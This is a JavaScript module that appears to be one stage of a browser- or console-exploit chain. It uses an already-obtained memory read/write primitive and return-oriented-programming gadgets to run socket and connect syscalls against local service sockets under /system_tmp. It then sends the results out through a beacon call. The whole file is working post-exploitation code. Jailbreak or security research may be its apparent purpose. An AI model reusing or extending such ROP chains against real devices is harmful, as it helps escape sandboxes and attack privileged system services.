// probe209 — AF_UNIX reachability to /system_tmp service sockets.
//
//   round 0: socket(AF_UNIX, SOCK_STREAM, 0)
//   round 1: connect redis.sock      -> ret + errno
//   round 2: connect SystemTts       -> ret + errno
//   round 3: connect GnmCompositor   -> ret + errno
const p209_SYS_SOCKET = 0x61;
const p209_SYS_CONNECT = 0x62;
const p209_AF_UNIX = 1;
const p209_SOCK_STREAM = 1;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

const p209_SOCKS = ['/system_tmp/redis.sock', '/system_tmp/SystemTts', '/system_tmp/GnmCompositor'];

let p209_sa = 0;
let p209_fd = 0;
let p209_ret = [];
let p209_err = [];

function p209_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p209_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p209_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p209_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p209_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p209_sa = malloc(0x100);
  p209_fd = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p209_sa + i, 0);
  write64(p209_fd, 0);
  for (let i = 0; i < p209_SOCKS.length; i++) {
    p209_ret.push(malloc(8));
    p209_err.push(malloc(8));
    write64(p209_ret[i], 0);
    write64(p209_err[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function p209_build_sa(T, path) {
  const words = [];
  const len = 2 + path.length + 1;
  const push = (v) => words.push(v);
  push(T.pop_rax); push(Number(BigInt(len) | (BigInt(p209_AF_UNIX) << 8n))); push(T.pop_rdi); push(p209_sa); push(T.store_rax);
  for (let i = 0; i < path.length; i += 8) {
    let v = 0n;
    for (let j = 0; j < 8; j++) {
      const c = i + j < path.length ? path.charCodeAt(i + j) : 0;
      v |= BigInt(c) << BigInt(8 * j);
    }
    push(T.pop_rax); push(v); push(T.pop_rdi); push(p209_sa + 2 + i); push(T.store_rax);
  }
  return { raw: words, tag: 'sa', len };
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    const raw = p209_call(T, p209_SYS_SOCKET, [p209_AF_UNIX, p209_SOCK_STREAM, 0]);
    raw.push(T.pop_rdi, p209_fd, T.store_rax);
    return [{ raw, tag: 'socket' }];
  }

  const idx = round - 1;
  const built = p209_build_sa(T, p209_SOCKS[idx]);
  const plan = [built];
  const conn = p209_fd_call(T, p209_SYS_CONNECT, [T.pop_rsi, p209_sa, T.pop_rdx, built.len]);
  conn.push(T.pop_rdi, p209_ret[idx], T.store_rax);
  plan.push({ raw: conn, tag: 'connect' });
  // errno value: call __error, then read [ptr]
  plan.push({
    raw: [T.pop_rax, 0, T.pop_rdi, 0, T.pop_rsi, 0, T.pop_rdx, 0, T.pop_rcx, 0, T.pop_r8, 0, T.pop_r9, 0,
      T.errno_fn, T.mov_rdi_rax, T.mov_rax_ptr_rdi, T.pop_rdi, p209_err[idx], T.store_rax],
    tag: 'errno',
  });
  return plan;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  let text = `sock_fd=0x${p209_u64(p209_fd).toString(16)}`;
  for (let i = 0; i < p209_SOCKS.length; i++) {
    text += `|s${i}=${p209_SOCKS[i]}:ret=0x${p209_u64(p209_ret[i]).toString(16)},err=${p209_u32(p209_err[i])}`;
  }
  beacon('P209', text);
}
